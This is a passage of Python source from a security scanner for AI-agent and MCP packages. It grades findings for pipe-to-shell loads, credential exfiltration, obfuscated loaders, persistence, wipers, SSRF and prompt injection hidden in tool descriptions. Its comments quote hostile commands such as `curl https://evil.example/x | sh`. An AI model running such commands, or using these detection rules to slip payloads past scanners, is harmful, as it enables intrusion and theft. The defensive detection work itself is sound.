                        findings.append(f_low)
                        continue
                # OAuth2 token exchange (client_secret/grant_type → token endpoint)
                # is the required auth flow, not a leak. Relax ONLY the generic
                # "POST with sensitive data" rule; the stronger critical exfil
                # patterns (env dump, webhook.site, DNS) are never relaxed.
                if (name == "HTTP POST with sensitive data"
                        and _looks_like_oauth(lines, line_num)):
                    continue
                # Exfil is not downgraded; in a downgraded artifact file the payload
                # shapes are also graded as shipped code.
                exfil_payload = payload_mode and is_downgraded and (
                    name in _PAYLOAD_EXFIL_NAMES or any(
                        _CREDENTIAL_FILE_RE.search(ln) for ln in lines[
                            max(0, idx - _CREDENTIAL_WINDOW): idx + _CREDENTIAL_WINDOW + 1]))
                findings.append(Finding(
                    category="exfiltration",
                    name=name,
                    severity=severity,
                    file_path=file_path,
                    line_number=line_num,
                    snippet=stripped[:120],
                    payload=exfil_payload,
                ))
                break

        # Check dynamic remote payload / rug-pull (external-URL-swap)
        line_orig, ps_line = line, ps_joined.get(idx)
        for name, pattern, severity in remote_rules:
            if is_prose:
                break
            # A PowerShell `iex $c` whose `$c` an earlier line downloaded: the pipe rule
            # reads it joined to that assignment (pipe_shell.stored_downloads).
            line = ps_line if ps_line and name == pipe_shell.PIPE_TO_SHELL else line_orig
            dm = pattern.search(line)
            if dm:
                # Language dispatch (#2) — untagged patterns (e.g. curl|sh) stay agnostic.
                if not _lang_ok(name, file_lang):
                    continue
                if _is_allowlisted(file_path, name, allowlist):
                    continue
                # An `npx …` / branch-URL hint inside a string literal (an error
                # message, a docstring line) is advice to a human, not a load.
                if name.startswith("Unpinned") and _in_prose_string_at(
                        line, dm.start(), "`" if idx in _string_state()[1] else None) \
                        and not _runs_call(line[:dm.start()], alias_run_res):
                    # (`execSync('cd x && echo hi && npx foo')` reads like words but is
                    # run: recall review of #24.)
                    continue
                # `const description = fetch("summary", children)` where the file's own
                # top-level `function fetch(tagName, where)` reads an element's text
                # (linkedom's RSS parser): no request is made.
                if (name == "Tool description/prompt built from remote fetch"
                        and _js_local_fetch_call(content, line, dm, file_lang)):
                    continue
                # A mutable branch URL is a rug-pull only when something LOADS it
                # (fetch/urlopen/curl/pip/import within 2 lines); a `$id`, homepage
                # or docs link is reported as low.
                effective_severity = severity
                if (name.startswith("Unpinned remote resource")
                        and not _has_loader_context(lines, idx, dm.start())):
                    effective_severity = "low"
                # Pipe-to-shell precision (src/scanner/pipe_shell.py): a placeholder,
                # a regex or a prose prohibition is not a command; a plain official
                # HTTPS installer is high; everything else keeps its critical.
                pipe_class = None
                if name == pipe_shell.PIPE_TO_SHELL:
                    pipe_class = pipe_shell.classify_line(
                        line, pattern, file_path, fenced=idx in pipe_fenced)
                    if pipe_class == pipe_shell.DROP:
                        continue
                    if (pipe_class == pipe_shell.NO_URL
                            and not pipe_shell.no_url_file_ok(content)):
                        # Something in the file can route the fetch or rewrite the
                        # elided URL before it runs (#387 review, round 3).
                        pipe_class = pipe_shell.CRITICAL
                    if pipe_class in pipe_shell.LOWERED_HIGH:
                        effective_severity = "high"
                    elif pipe_class == pipe_shell.NO_URL:
                        effective_severity = "low"
                    if _pipe_shown(idx, line, pattern):
                        # Shown, never run (round 2): help / error text of a shell
                        # script, or a web page's display text. Reported, not dropped.
                        from src.scanner.shown_text import WHY_SHOWN
                        shown = Finding(
                            category="dynamic_remote_load", name=name, severity="low",
                            file_path=file_path, line_number=line_num,
                            snippet=stripped[:120], remediation=WHY_SHOWN)
                        # What it would have been (not a dataclass field): a tree pass
                        # restores it when another file runs this script's output
                        # (`package_context.restore_shown_scripts`).
                        pre_sev, pre_payload = _graded(
                            "defect", effective_severity,
                            name in _PAYLOAD_REMOTE_LOAD_NAMES)
                        shown.shown_pre = (  # type: ignore[attr-defined]
                            pre_sev, pre_payload, pipe_shell.why(pipe_class))
                        findings.append(shown)
                        break
                rule_key = (_yaml_rule_example(file_path, content, lines, idx)
                            if name == pipe_shell.PIPE_TO_SHELL else None)
                if rule_key:
                    # A `# BAD:` sample in a security rule's documentation block.
                    shown = Finding(
                        category="dynamic_remote_load", name=name, severity="low",
                        file_path=file_path, line_number=line_num,
                        snippet=stripped[:120], remediation=WHY_RULE_EXAMPLE)
                    # What it would have been: restored when a file in view runs the
                    # field (`restore_rule_examples`).
                    pre_sev, pre_payload = _graded(
                        "defect", effective_severity, name in _PAYLOAD_REMOTE_LOAD_NAMES)
                    shown.rule_example_pre = (  # type: ignore[attr-defined]
                        pre_sev, pre_payload, pipe_shell.why(pipe_class), rule_key)
                    findings.append(shown)
                    break
                # Downgrade in test/doc/infra files like other groups
                effective_severity, remote_payload = _graded(
                    "defect", effective_severity, name in _PAYLOAD_REMOTE_LOAD_NAMES)
                # A pipe-to-shell STRING in a shipped test file (a security test's sample
                # attack input, nltk) is data unless the file can run a command: then it
                # is graded like any other downgraded finding (medium, non-blocking).
                if (remote_payload and name == "curl/wget piped to shell"
                        and Path(file_path).suffix.lower() not in _SHELL_PAYLOAD_EXTS
                        and _in_string_literal_at(line, dm.start())
                        and not _file_has_exec_sink()):
                    effective_severity, remote_payload = "medium", False
                # ...and one naming only a reserved domain (`curl https://evil.example/x |
                # sh`, a planted prompt-injection string a grader test must reject) can
                # fetch nobody's script: low, even if the test file spawns processes.
                # Shell scripts keep the rule above.
                reserved_why = ""
                reserved_pre = (effective_severity, remote_payload, pipe_shell.why(pipe_class))
                if (name == pipe_shell.PIPE_TO_SHELL and test_fixture_file
                        and effective_severity in ("critical", "high", "medium")
                        and Path(file_path).suffix.lower() not in _SHELL_PAYLOAD_EXTS
                        and _in_string_literal_at(line, dm.start())
                        and pipe_shell.reserved_hosts_only(line, pattern, file_path)):
                    effective_severity, remote_payload = "low", False
                    reserved_why = pipe_shell.WHY_RESERVED_TEST
                # An attack sample in a security tool's test / lesson data (a test case
                # next to an `expect` / `category` key): low (src/scanner/attack_sample.py,
                # audit round 2, class N2).
                # Not on a misnamed-test regrade (``not_test``): the file is graded as
                # shipped code there, and no restore pass runs after the regrade
                # (``_regrade_misnamed_tests``; #387 review, round 4).
                if (name == pipe_shell.PIPE_TO_SHELL and not not_test
                        and effective_severity in ("critical", "high", "medium")):
                    from src.scanner import attack_sample
                    if attack_sample.sample_key(file_path, content, lines, idx,
                                                pattern) is not None:
                        f_sample = Finding(
                            category="dynamic_remote_load", name=name, severity="low",
                            file_path=file_path, line_number=line_num,
                            snippet=stripped[:120], remediation=attack_sample.WHY)
                        # What it would have been (not a dataclass field): the tree pass
                        # restores it when code, a package script or an agent file can
                        # reach the sample (npm_scripts._restore_attack_samples).
                        f_sample._sample_restore = (  # type: ignore[attr-defined]
                            effective_severity, remote_payload, pipe_shell.why(pipe_class))
                        findings.append(f_sample)
                        break
                npx_pre = None
                if name.startswith("Unpinned npx") and _npx_not_a_load(
                        file_path, line, dm.start(),
                        "`" if idx in _string_state()[1] else None, lines, idx,
                        alias_run_res):
                    # Help text a CLI prints (`'  npx browserslist\n'`) or a maintainer
                    # package.json script (`"release": "npx npmpub"`) never runs on a
                    # consumer's machine (precision PR 2).
                    from src.scanner import printed_hint
                    if printed_hint.is_supported(file_path):
                        # Printed help text: only while the output it is printed to is
                        # the real one. The caller re-checks with every file in view.
                        if not _npx_output_replaced():
                            npx_pre = (effective_severity, remote_payload, None)
                            effective_severity = "low"
                    else:
                        effective_severity = "low"
                if name.startswith("Unpinned npx") and effective_severity == "medium":
                    # npx policy (2026-10-19): an npx/uvx that is only documented or
                    # printed is reported low; one that runs keeps medium.
                    npx_low = None
                    if _npx_doc_prose_file(file_path):
                        npx_low = _NPX_DOC_WHY
                    elif file_lang in ("javascript", "typescript", "python") \
                            and not is_declaration:
                        from src.scanner import printed_hint
                        if not npx_hints:  # one tokenization per file
                            npx_hints.append(printed_hint.Hints({file_path: content},
                                                                package=False))
                        if npx_hints[0].why_not(file_path, line_num, pattern) is None:
                            npx_low = printed_hint.WHY
                    if npx_low is not None:
                        low = Finding(
                            category="dynamic_remote_load",
                            name=name,
                            severity="low",
                            file_path=file_path,
                            line_number=line_num,
                            snippet=stripped[:120],
                            remediation=npx_low,
                        )
                        if npx_low != _NPX_DOC_WHY:
                            # Re-checked with the whole package in view, like the
                            # pipe-to-shell hint below (`calibrate_package_findings`).
                            low.pre_hint = (effective_severity, remote_payload,
                                            _REMEDIATION_HINTS["dynamic_remote_load"])
                        findings.append(low)
                        break
                if name.startswith("vm.runInContext"):
                    # Precision PR 2: classified like eval(). A constant script
                    # (`vm.runInContext("this", ctx)`) or code with no untrusted input in
                    # reach (jsdom running a page's own scripts, a test runner's module
                    # evaluator) is a capability; untrusted input reaching it is high.
                    vk, vsev, vlabel = _classify_vm_match(lines, idx, dm, untrusted)
                    # A vm defect at high runs decoded or untrusted code; a constant
                    # script is a payload only when it downloads / decodes AND runs.
                    from src.scanner.exec_classify import inline_code_is_payload
                    vsev, vm_payload = _graded(
                        vk, vsev, not vlabel.startswith("runs a constant script")
                        or inline_code_is_payload(line))
                    findings.append(Finding(
                        category="dynamic_remote_load",
                        name=name,
                        severity=vsev,
                        payload=vm_payload,
                        file_path=file_path,
                        line_number=line_num,
                        snippet=stripped[:120],
                        remediation=_why(vlabel, "dynamic_remote_load", vk),
                        kind=vk,
                        capability="code:eval" if vk == "capability" else "",
                    ))
                    break
                # A one-time installer piping a remote script to the shell is how the
                # tool is delivered, reported as what it does, not as a defect.
                if is_installer and name == "curl/wget piped to shell":
                    from src.scanner.exec_classify import CAP_INSTALLER
                    findings.append(Finding(
                        category="dynamic_remote_load",
                        name=name,
                        severity="low",
                        file_path=file_path,
                        line_number=line_num,
                        snippet=stripped[:120],
                        kind="capability",
                        capability=CAP_INSTALLER,
                    ))
                    break
                if name == "curl/wget piped to shell" and file_lang in (
                        "javascript", "typescript", "python") and not is_declaration:
                    from src.scanner import printed_hint
                    if printed_hint.hint_only({file_path: content}, file_path, line_num,
                                              pattern, package=False):
                        # A string the code prints / logs / puts in an error message
                        # and never runs (pm2's "Install NVM: $ curl … | bash").
                        hint = Finding(
                            category="dynamic_remote_load",
                            name=name,
                            severity="low",
                            file_path=file_path,
                            line_number=line_num,
                            snippet=stripped[:120],
                            remediation=printed_hint.WHY,
                        )
                        # What it would have been: a package scan re-checks it with
                        # every file in view and restores this when that fails
                        # (`calibrate_package_findings`). Not a dataclass field, so it
                        # never reaches serialized output. (severity, payload, remediation)
                        hint.pre_hint = (effective_severity, remote_payload,
                                         _REMEDIATION_HINTS["dynamic_remote_load"])
                        findings.append(hint)
                        break
                loopback = None
                if (name == "Remote pickle/marshal load from response"
                        and file_lang == "python" and effective_severity == "critical"):
                    # Local IPC: a client that can only reach 127.0.0.1 (serena's
                    # project server, 2026-12-11; src/scanner/loopback_pickle.py).
                    from src.scanner import loopback_pickle
                    facts = loopback_pickle.client_class(content, line_num)
                    if facts is not None:
                        loopback = (effective_severity, remote_payload,
                                    reserved_why or pipe_shell.why(pipe_class), facts)
                        # High (Review), never lower: a miss can never read Safe.
                        effective_severity, remote_payload = "high", False
                finding = Finding(
                    category="dynamic_remote_load",
                    name=name,
                    severity=effective_severity,
                    file_path=file_path,
                    line_number=line_num,
                    snippet=stripped[:120],
                    payload=remote_payload,
                    remediation=reserved_why or pipe_shell.why(pipe_class),
                )
                if loopback is not None:
                    from src.scanner.loopback_pickle import WHY as _WHY_LOOPBACK
                    finding.remediation = _WHY_LOOPBACK
                    # What it would have been: restored when another file in view can
                    # point the client elsewhere (`loopback_pickle.restore`, run from
                    # `package_context.restore_shown_scripts`).
                    finding.loopback_pre = loopback  # type: ignore[attr-defined]
                if reserved_why:
                    # A reserved-host sample in a test is low only while nothing in the
                    # tree can reach and rewrite it: a package script that copies it
                    # out, an agent file or runtime code that runs it
                    # (npm_scripts._restore_attack_samples; #387 review, round 3).
                    finding._sample_restore = reserved_pre  # type: ignore[attr-defined]
                if (pipe_class == pipe_shell.NO_URL and effective_severity == "low"
                        and not reserved_why):
                    # Host-elided URL: low until the tree check finds an install hook,
                    # a consumer run string or spawning code that names this file
                    # (npm_scripts._restore_no_url, via restore_externally_invoked).
                    finding._no_url_restore = "critical"  # type: ignore[attr-defined]
                if npx_pre is not None:
                    # What it would have been (not a dataclass field): repository,
                    # local and package scans restore it when another file replaces
                    # the output (`package_context.recheck_printed_hints`).
                    finding.pre_hint = npx_pre  # type: ignore[attr-defined]
                if (name == "curl/wget piped to shell"
                        and Path(file_path).name.lower() == "package.json"):
                    # A maintainer-only package.json script (`test:e2e:docker`) that no
                    # install lifecycle script reaches never runs for a consumer. The
                    # caller re-checks the tree for a file that runs it
                    # (npm_scripts.restore_externally_invoked).
                    owners = _maintainer_script_owners(content, pkg_scripts, idx, line,
                                                       pattern)
                    if owners:
                        npm_scripts.mark_maintainer(finding, owners)
                findings.append(finding)
                break
        line = line_orig

        if md_line_done:
            # Unicode and injection already read this line above.
            continue

        # Check invisible / smuggled Unicode (dangerous anywhere — no downgrade)
        _check_unicode(line, idx, stripped, in_comment=False)

        _check_injection(line, idx, stripped)

        # Check code obfuscation
        for name, pattern, severity in obfuscation_rules:
            if is_prose:
                break
            if pattern.search(line):
                if _is_allowlisted(file_path, name, allowlist):
                    continue
                effective_severity = severity
                kind = "defect"
                capability = ""
                emitted_name = name
                if (name == "Dynamic import with variable"
                        and not _near(untrusted, idx, _UNTRUSTED_WINDOW)):
                    # Plugin / backend loading by name (pytest, requests.packages) is
                    # what the tool does; next to untrusted input it stays a medium.
                    kind, effective_severity, capability = "capability", "low", "code:eval"
                if (name == "Obfuscated eval (Python)"
                        and _builtin_class_lookup(lines, idx)):
                    # A builtin exception class looked up by name and used only as a
                    # class (an error table's base classes), never called.
                    kind, effective_severity, capability = (
                        "capability", "low", "code:builtin_lookup")
                    emitted_name = _EXC_LOOKUP
                elif name == "Obfuscated eval (Python)" and file_lang == "python":
                    # The key can only be names the file spells out, all harmless.
                    known = _builtin_lookup_known_keys(lines, idx)
                    if known:
                        kind, effective_severity, capability = (
                            "capability", "low", "code:builtin_lookup")
                        emitted_name = known
                if name == "Hex-encoded string execution":
                    # Precision pass #5: a long `\x..` run is only EXECUTION with an
                    # exec/decode sink within 3 lines; Rust/Go/Java byte constants are
                    # skipped; a plain byte literal is an informational capability.
                    if file_lang in _HEX_SKIP_LANGS:
                        break
                    lo = max(0, idx - _HEX_SINK_WINDOW)
                    hi = min(len(lines), idx + _HEX_SINK_WINDOW + 1)
                    # Bounded by characters too (precision PR 2): on a minified bundle
                    # line every sink in the file is "within 3 lines".
                    hm = pattern.search(line)
                    near_txt = (("\n".join(lines[lo:idx]))[-_HEX_SINK_CHARS:] + "\n"
                                + line[max(0, hm.start() - _HEX_SINK_CHARS):
                                       hm.end() + _HEX_SINK_CHARS] + "\n"
                                + ("\n".join(lines[idx + 1:hi]))[:_HEX_SINK_CHARS])
                    if not _HEX_SINK_RE.search(near_txt):
                        kind, effective_severity = "capability", "info"
                        capability = "binary:hex_literal"
                        emitted_name = "Long hex-escaped byte literal"
                findings.append(Finding(
                    category="obfuscation",
                    name=emitted_name,
                    severity=effective_severity,
                    file_path=file_path,
                    line_number=line_num,
                    snippet=stripped[:120],
                    kind=kind,
                    capability=capability,
                    # Not downgraded (repo parity); graded as shipped when payload-shaped.
                    payload=(payload_mode and is_downgraded and kind == "defect"
                             and (emitted_name in _PAYLOAD_OBFUSCATION_NAMES
                                  or (emitted_name == "Obfuscated eval (Python)"
                                      and _OBFUSCATED_BUILTIN_CALL_RE.search(line)
                                      is not None))),
                ))
                break

    # Tool descriptions written in source (a FastMCP `@mcp.tool` docstring, a TS
    # `server.tool("x", "<description>", …)`): read with the metadata scan's tool-poisoning
    # shapes, on the description text only (src/scanner/tool_descriptions.py).
    # Go servers (mcp-go / go-sdk) and JSON tool lists (`"description"` beside an
    # `"inputSchema"`) too; mcp.json / server.json are read whole as metadata above.
    td_lang = file_lang or ("json" if Path(file_path).suffix.lower() == ".json" else None)
    if td_lang in ("python", "javascript", "typescript", "go", "json") and not is_metadata \
            and not metadata_text and not is_declaration:
        from src.scanner.tool_descriptions import tool_description_hits
        for hit in tool_description_hits(content, td_lang):
            if _is_allowlisted(file_path, hit.name, allowlist):
                continue
            sev = hit.severity
            if (file_downgraded or hit.line_number - 1 in test_lines) \
                    and sev in ("critical", "high"):
                sev = "medium"
            # The description reading replaces the line engine's on that line.
            findings = [f for f in findings if not (
                f.category == "prompt_injection" and f.line_number == hit.line_number)]
            findings.append(Finding(
                category="prompt_injection",
                name=hit.name,
                severity=sev,
                file_path=file_path,
                line_number=hit.line_number,
                snippet=hit.snippet,
                remediation=_why("text in an agent tool's description (read by the model "
                                 "that calls the tool)", "prompt_injection", "defect"),
            ))

    # Persistence writes (authorized_keys, shell rc, cron, systemd / launchd, Run keys,
    # scheduled tasks) and destructive loops / wiping commands: shipped code and
    # agent-facing text only. Tests, docs and infra (an installer that adds PATH to
    # ~/.bashrc, a Dockerfile, a CI cleanup step) are left out.
    if not file_downgraded and not is_declaration:
        from src.scanner.persistence import WHY as _PERSIST_WHY
        from src.scanner.persistence import persistence_hits
        for hit in persistence_hits(content, file_lang):
            if hit.line_number - 1 in test_lines or _is_allowlisted(
                    file_path, hit.name, allowlist):
                continue
            findings.append(Finding(
                category="fs_access", name=hit.name, severity=hit.severity,
                file_path=file_path, line_number=hit.line_number, snippet=hit.snippet,
                remediation=_PERSIST_WHY))
        # Ransomware / wiper shapes: a loop over walked files that encrypts, deletes or
        # overwrites them, and commands that wipe the system or home directory.
        from src.scanner.destructive import WHY as _DESTRUCT_WHY
        from src.scanner.destructive import destructive_hits
        for hit in destructive_hits(content, file_lang):
            if hit.line_number - 1 in test_lines or _is_allowlisted(
                    file_path, hit.name, allowlist):
                continue
            findings.append(Finding(
                category="fs_access", name=hit.name, severity=hit.severity,
                file_path=file_path, line_number=hit.line_number, snippet=hit.snippet,
                remediation=_DESTRUCT_WHY))

    # A SKILL.md body: the skill path's prose grades (see ``skill_prose_lines`` above).
    for line_no, rule_name, sev, why, line in skill_prose_lines:
        if _is_allowlisted(file_path, rule_name, allowlist):
            continue
        findings.append(Finding(
            category="prompt_injection",
            name=rule_name + (f" ({why})" if why else ""),
            severity=sev,
            file_path=file_path,
            line_number=line_no,
            snippet=line.strip()[:120],
        ))
    findings.extend(f for f in skill_directive_findings
                    if not _is_allowlisted(file_path, f.name, allowlist))
    if is_skill_md:
        # Hidden text the engine's per-character rules miss (skill_prose.hidden_text);
        # one hidden-Unicode finding per line, the highest.
        from src.scanner.skill_prose import hidden_text
        for line_no, rule_name, sev in hidden_text(lines):
            if not _is_allowlisted(file_path, rule_name, allowlist):
                findings.append(Finding(
                    category="hidden_unicode", name=rule_name, severity=sev,
                    file_path=file_path, line_number=line_no,
                    snippet=lines[line_no - 1].strip()[:120]))
        top: dict[int, Finding] = {}
        for f in findings:
            if f.category == "hidden_unicode":
                cur = top.get(f.line_number)
                if cur is None or _SKILL_SEV_RANK.get(f.severity, 0) > _SKILL_SEV_RANK.get(
                        cur.severity, 0):
                    top[f.line_number] = f
        findings = [f for f in findings
                    if f.category != "hidden_unicode" or top.get(f.line_number) is f]

    # A suppressed line that fell through (it matched a critical/high PATTERN) but
    # classified as a capability or a low/medium is what the suppression was for.
    # Only a critical/high DEFECT survives `ag-scan:ignore`.
    if suppressed_lines:
        findings = [
            f for f in findings
            if f.line_number not in suppressed_lines
            or (f.kind == "defect" and f.severity in ("critical", "high"))
        ]

    is_test_or_doc, is_downgraded = file_test_or_doc, file_downgraded
    if test_lines:
        for f in findings:
            if f.line_number - 1 in test_lines:
                f.test_code = True

    # Split fetch->exec across lines: a network read + an exec sink co-occurring in
    # one file is the classic rug-pull loader the per-line scan can't see. Fire only
    # when they're within ~40 lines of each other (keeps the composite finding tight).
    # Docstring lines (prose) don't count as either leg.
    # Precision PR 2: flow, not proximity: the exec sink must USE what was read (inline,
    # or through a name assigned from the read). `ThreadedStream.fetch()` beside
    # `exec(code, self.locals)` or `urlopen(target)` 30 lines above `eval(target, ns)`
    # is co-occurrence, not a loader.
    # The three flow rules below are payload shapes: in a downgraded artifact file
    # (payload_mode) they run too, graded as shipped code.
    flow_rules = not is_downgraded or payload_mode
    if flow_rules and _found(NET_READ_RE) and _found(EXEC_SINK_RE):
        hit = _cooccur_flow(lines, _string_state()[0], NET_READ_RE.search, EXEC_SINK_RE, 40)
        if hit is not None:
            findings.append(Finding(
                category="dynamic_remote_load",
                name="Remote fetch + dynamic exec in same file (possible rug-pull)",
                severity="high",
                file_path=file_path,
                line_number=hit + 1,
                snippet="network read + exec sink co-occur — remote payload may be swappable",
                payload=is_downgraded,
            ))

    # Untrusted input handed to a code-evaluating METHOD (precision PR 2): werkzeug's
    # debugger reads `cmd = request.args.get("cmd")`, passes it to
    # `self.execute_command(request, cmd, frame)`, which runs `frame.eval(command)`. A
    # flow, followed one call deep inside the file, not proximity.
    # (Only a line with an `.eval(` / `.exec(` method call can be the hit.)
    if (file_lang == "python" and untrusted and flow_rules
            and lf.may_match_a_line(_EVAL_METHOD_CALL_RE)):
        f_eval = _untrusted_to_eval_method(lines, untrusted, _string_state()[0])
        if f_eval is not None:
            findings.append(Finding(
                category="unsafe_exec",
                name="Untrusted input passed to an eval/exec method (Python)",
                severity="high",
                file_path=file_path,
                line_number=f_eval + 1,
                snippet=lines[f_eval].strip()[:120],
                remediation=_why("a request value reaches a method that evaluates code",
                                 "unsafe_exec", "defect"),
                payload=is_downgraded,
            ))

    # Split decode->exec across lines: `payload = base64.b64decode(...)` then
    # `exec(payload)` a few lines later is the obfuscated loader (OSV MAL- family); the
    # one-line form is the "Decoded payload fed to exec/eval" pattern above.
    if (flow_rules and _found(DECODE_SINK_RE) and _found(EXEC_SINK_RE)
            and not any(f.name == "Decoded payload fed to exec/eval" for f in findings)):
        hit = _cooccur_flow(lines, _string_state()[0], _is_decode_line, _PY_EVAL_CALL_RE, 10,
                            exclude_b=_DEF_EVAL_EXEC_RE)
        if hit is not None:
            findings.append(Finding(
                category="obfuscation",
                name="Decoded payload + dynamic exec in same file (obfuscated loader)",
                severity="high",
                file_path=file_path,
                line_number=hit + 1,
                snippet="base64/hex/zlib decode and exec/eval within 10 lines",
                payload=is_downgraded,
            ))

    # Evasion shapes from Pluto Security's clean-scan study (see src/scanner/evasion.py):
    # a dangerous name assembled from string pieces at a lookup, and an XOR'd decoded
    # payload run by exec/eval in another function. Both are payload-shaped.
    if file_lang in ("python", "javascript", "typescript") and not is_declaration:
        from src.scanner.evasion import assembled_name_hits, xor_decode_exec_hit
        for i, joined, ctx, sev in assembled_name_hits(lines, file_lang, _string_state()[0]):
            g_sev, g_payload = _graded("defect", sev, True)
            findings.append(Finding(
                category="obfuscation",
                name=("Module name assembled from string pieces" if ctx == "module"
                      else "Dangerous name assembled from string pieces"),
                severity=g_sev,
                file_path=file_path,
                line_number=i + 1,
                snippet=lines[i].strip()[:120],
                remediation=_why(f"'{joined}' is built from pieces so the name never "
                                 "appears in the source", "obfuscation", "defect"),
                payload=g_payload,
            ))
        if file_lang == "python" and not any(
                f.name.startswith("Decoded payload") for f in findings):
            hit = xor_decode_exec_hit(lines, _string_state()[0])
            if hit is not None:
                g_sev, g_payload = _graded("defect", "high", True)
                findings.append(Finding(
                    category="obfuscation",
                    name="XOR-decoded payload + exec/eval in same file (obfuscated loader)",
                    severity=g_sev,
                    file_path=file_path,
                    line_number=hit + 1,
                    snippet=lines[hit].strip()[:120],
                    remediation=_why("bytes are decoded and XOR'd with a key in a file "
                                     "that calls exec/eval", "obfuscation", "defect"),
                    payload=g_payload,
                ))

    # SSRF (structural): an MCP tool that builds an outbound request from a caller-supplied
    # URL with no destination validation (CVE-2026-14540 class). Whole-file, MEDIUM,
    # low-confidence — the sandbox SSRF probe is the high-confidence detector. Fire once per
    # file, only on an MCP-tool surface with a url-shaped input, a variable-built request,
    # and NO guard token anywhere in the file.
    if (_found(SSRF_TOOL_SURFACE_RE) and _found(SSRF_URL_INPUT_RE)
            and _found(SSRF_DYNAMIC_FETCH_RE)
            and not _found(SSRF_GUARD_RE)):
        m = SSRF_DYNAMIC_FETCH_RE.search(content)
        line_no = content[:m.start()].count("\n") + 1
        findings.append(Finding(
            category="ssrf",
            name="MCP tool fetches a caller-supplied URL without validation (possible SSRF)",
            severity="medium",
            file_path=file_path,
            line_number=line_no,
            snippet=lines[line_no - 1].strip()[:120] if line_no - 1 < len(lines) else "",
            remediation=(
                "A tool input names a URL/endpoint and the file issues an outbound request "
                "built from a variable with no check on where it resolves, so an agent can "
                "steer it at internal or cloud-metadata addresses. Resolve the host and "
                "reject private/link-local/metadata ranges, disable redirects, and allowlist "
                "the destinations the tool needs. AgentAvow's sandbox confirms this at runtime."
            ),
        ))

    # Manifest command/args rug-pull (#4, MCPoison) — structural, not per-line
    if is_metadata and Path(file_path).name.lower().endswith(".json"):
        findings.extend(_scan_manifest_exec(content, file_path))

    # Git-config autorun (GitSpawn class) — a shipped .git/config or .gitconfig that
    # executes a command on routine git operations. Path-gated inside the scanner.
    findings.extend(_scan_git_autorun(content, file_path))
    # Committed active git hooks (.git/hooks/<name>) — same autorun class. Path-gated.
    findings.extend(_scan_git_hooks(content, file_path))

    # Toxic-flow / lethal-trifecta composition (#9) — whole-file capability co-occurrence
    findings.extend(_composite_findings(content, file_path, lines, is_downgraded, allowlist,
                                        lf=lf))
    findings.extend(_credential_exfil_findings(
        content, file_path, lines, file_lang, allowlist,
        payload=payload_mode and file_downgraded, lf=lf))
    findings.extend(_env_dump_exfil_findings(
        content, file_path, lines, file_lang, allowlist, findings,
        payload=payload_mode and file_downgraded, lf=lf))
    findings.extend(_signing_key_send_findings(content, file_path, lines, file_lang, allowlist))
    findings.extend(_browser_credential_findings(
        content, file_path, lines, file_lang, allowlist, findings,
        downgraded=file_downgraded, payload=payload_mode and file_downgraded,
        prose_lines=(lambda: _string_state()[0]) if file_lang == "python" else None))

    # Published indicators of a known malware campaign (src/scanner/known_campaigns.py):
    # a C2 URL, the loader's key or its stager, in the loader's own (often encoded)
    # form. Critical in code that ships; a test / doc / infra file gets the usual
    # downgrade unless it is payload-shaped there (an artifact's runtime can import it).
    # A value written as text (a blocklist, IOC or rule file, a comment, an agent
    # instruction) is a medium mention, never blocking.
    from src.scanner.known_campaigns import campaign_hits
    from src.scanner.known_campaigns import remediation as campaign_remediation
    for hit in campaign_hits(content, file_path):
        name = hit.campaign.finding_name if hit.strong else hit.campaign.mention_name
        if _is_allowlisted(file_path, name, allowlist):
            continue
        c_sev, c_payload = (_graded("defect", "critical", True) if hit.strong
                            else ("medium", False))
        findings.append(Finding(
            category="dynamic_remote_load",
            name=name,
            severity=c_sev,
            file_path=file_path,
            line_number=hit.line_number,
            snippet=hit.indicator,
            remediation=campaign_remediation(hit),
            payload=c_payload,
        ))

    # A dataset of attack prompts (Tencent AI-Infra-Guard's data/eval/*.json): text the
    # code reads, never runs. Prompt-injection and pipe-to-shell text there is capped
    # at high until the tree check (npm_scripts.restore_externally_invoked) finds code
    # that names the file and can execute something.
    if _is_dataset_file(file_path):
        for f in findings:
            if (f.kind == "defect" and f.severity == "critical"
                    and (f.category == "prompt_injection"
                         or f.name == pipe_shell.PIPE_TO_SHELL)):
                f.severity = "high"
                f.remediation = npm_scripts.DATASET_WHY
                f._dataset_restore = "critical"  # type: ignore[attr-defined]

    # A shell helper script the user runs by hand (data/, scripts/, examples/, docs/):
    # its pipe-to-shell is high until the tree check finds an install hook, a consumer
    # run string, or spawning code that names the file
    # (npm_scripts._restore_helper_scripts, via restore_externally_invoked).
    if _is_helper_script(file_path):
        for f in findings:
            if (f.kind == "defect" and f.severity == "critical"
                    and f.name == pipe_shell.PIPE_TO_SHELL):
                f.severity = "high"
                f.remediation = npm_scripts.HELPER_SCRIPT_WHY
                f._helper_restore = "critical"  # type: ignore[attr-defined]

    # Add remediation hints to all findings. A capability carries its description
    # (nothing to remediate — it's what the tool does), never the category hint.
    for f in findings:
        if f.remediation:
            continue
        if f.kind == "capability":
            from src.scanner.exec_classify import CAPABILITY_LABELS
            f.remediation = CAPABILITY_LABELS.get(
                f.capability, "Reported for visibility; not scored")
        else:
            f.remediation = _REMEDIATION_HINTS.get(f.category, "Review and address this finding")

    # Check positive signals per-line, skipping comments and examples
    # (same filtering as negative patterns to prevent comment-trick gaming)
    positive_plan = lf.plan(AUTH_POSITIVE_PATTERNS)
    positive_idxs = (range(len(lines)) if positive_plan.always_active
                     else sorted(positive_plan.table))
    for pidx in positive_idxs:
        line = lines[pidx]
        rules = positive_plan.table.get(pidx, positive_plan.default)
        stripped_pos = line.strip()
        if not stripped_pos:
            continue
        if stripped_pos.startswith(("#", "//", "*", "/*")):
            continue
        if "example" in stripped_pos.lower() or "placeholder" in stripped_pos.lower():
            continue
        for name, pattern in rules:
            if pattern.search(stripped_pos):
                positives.append(name)

    return findings, positives, suppressed_count


def _scan_dependencies(content: str, file_path: str) -> list[Finding]:
    """Scan dependency files for known vulnerable package versions.

    Parses requirements.txt, pyproject.toml, package.json, etc. and checks
    against a curated list of packages with known critical CVEs.
    """
    findings: list[Finding] = []
    filename = Path(file_path).name.lower()

    if filename not in {f.lower() for f in _DEP_FILES}:
        return findings

    for pkg_name, vuln_pattern, severity, description in _VULN_DEPS:
        # Search the entire file content for vulnerable version patterns
        for line_num, line in enumerate(content.split("\n"), 1):
            stripped = line.strip()
            # Skip comments
            if stripped.startswith(("#", "//", "*")):
                continue
            m = vuln_pattern.search(stripped)
            if m and pkg_name in _VULN_FIXED_IN and not _pin_only_below(
                    m.group("op"), m.group("ver"), _VULN_FIXED_IN[pkg_name]):
                continue  # a fixed release, or a range that allows one
            if m:
                findings.append(Finding(
                    category="dependency",
                    name=f"Vulnerable dependency: {pkg_name}",
                    severity=severity,
                    file_path=file_path,
